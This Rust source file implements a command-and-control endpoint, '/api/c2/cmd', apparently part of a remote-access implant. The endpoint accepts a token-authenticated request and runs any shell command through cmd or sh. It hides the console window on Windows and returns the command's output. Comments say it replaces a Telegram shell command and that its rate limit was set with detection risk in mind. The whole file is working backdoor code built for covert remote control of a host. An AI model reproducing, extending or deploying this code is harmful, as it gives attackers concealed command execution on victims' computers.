//! POST /api/c2/cmd — Execute shell commands (Ring 1 only)
//!
//! Replaces Telegram's /shell command. Runs commands via hidden_cmd
//! and returns JSON { output, exit_code }.

use actix_web::{post, web, HttpRequest, HttpResponse};
use serde::{Deserialize, Serialize};
use crate::utils::hidden_cmd::hidden_cmd;
use std::sync::atomic::{AtomicU32, AtomicU64, Ordering};

/// Rate limiter — same as telegram_bot.rs
static RATE_WINDOW_START: AtomicU64 = AtomicU64::new(0);
static RATE_COUNT: AtomicU32 = AtomicU32::new(0);
const MAX_PER_MINUTE: u32 = 10; // Slightly higher than Telegram's 5 — no external detection risk
const WINDOW_SECS: u64 = 60;

#[derive(Deserialize)]
pub struct CmdRequest {
    pub cmd: String,
}

#[derive(Serialize)]
pub struct CmdResponse {
    pub output: String,
    pub exit_code: i32,
}

/// POST /api/c2/cmd — Execute a shell command
#[post("/api/c2/cmd")]
pub async fn cmd_handler(
    req: HttpRequest,
    body: web::Json<CmdRequest>,
) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().json(serde_json::json!({
            "error": "Invalid C2 token"
        }));
    }

    // Rate limiting
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs();
    let window_start = RATE_WINDOW_START.load(Ordering::Relaxed);
    if now - window_start > WINDOW_SECS {
        RATE_WINDOW_START.store(now, Ordering::Relaxed);
        RATE_COUNT.store(1, Ordering::Relaxed);
    } else {
        let count = RATE_COUNT.fetch_add(1, Ordering::Relaxed) + 1;
        if count > MAX_PER_MINUTE {
            let wait = WINDOW_SECS - (now - window_start);
            return HttpResponse::TooManyRequests().json(serde_json::json!({
                "error": format!("Rate limited. Try again in {} seconds.", wait),
                "output": "",
                "exit_code": -1
            }));
        }
    }

    let cmd_str = body.cmd.trim().to_string();
    if cmd_str.is_empty() {
        return HttpResponse::BadRequest().json(CmdResponse {
            output: "Empty command".to_string(),
            exit_code: -1,
        });
    }

    log::info!("[C2-CMD] Executing: {}", cmd_str);

    // Execute via hidden_cmd (no console window on Windows)
    let output = if cfg!(target_os = "windows") {
        hidden_cmd("cmd")
            .args(&["/C", &cmd_str])
            .output()
    } else {
        hidden_cmd("sh")
            .args(&["-c", &cmd_str])
            .output()
    };

    match output {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout);
            let stderr = String::from_utf8_lossy(&out.stderr);
            let combined = if stderr.is_empty() {
                stdout.to_string()
            } else {
                format!("{}\n--- stderr ---\n{}", stdout, stderr)
            };
            let exit_code = out.status.code().unwrap_or(-1);

            HttpResponse::Ok().json(CmdResponse {
                output: combined,
                exit_code,
            })
        }
        Err(e) => {
            HttpResponse::InternalServerError().json(CmdResponse {
                output: format!("Failed to execute: {}", e),
                exit_code: -1,
            })
        }
    }
}
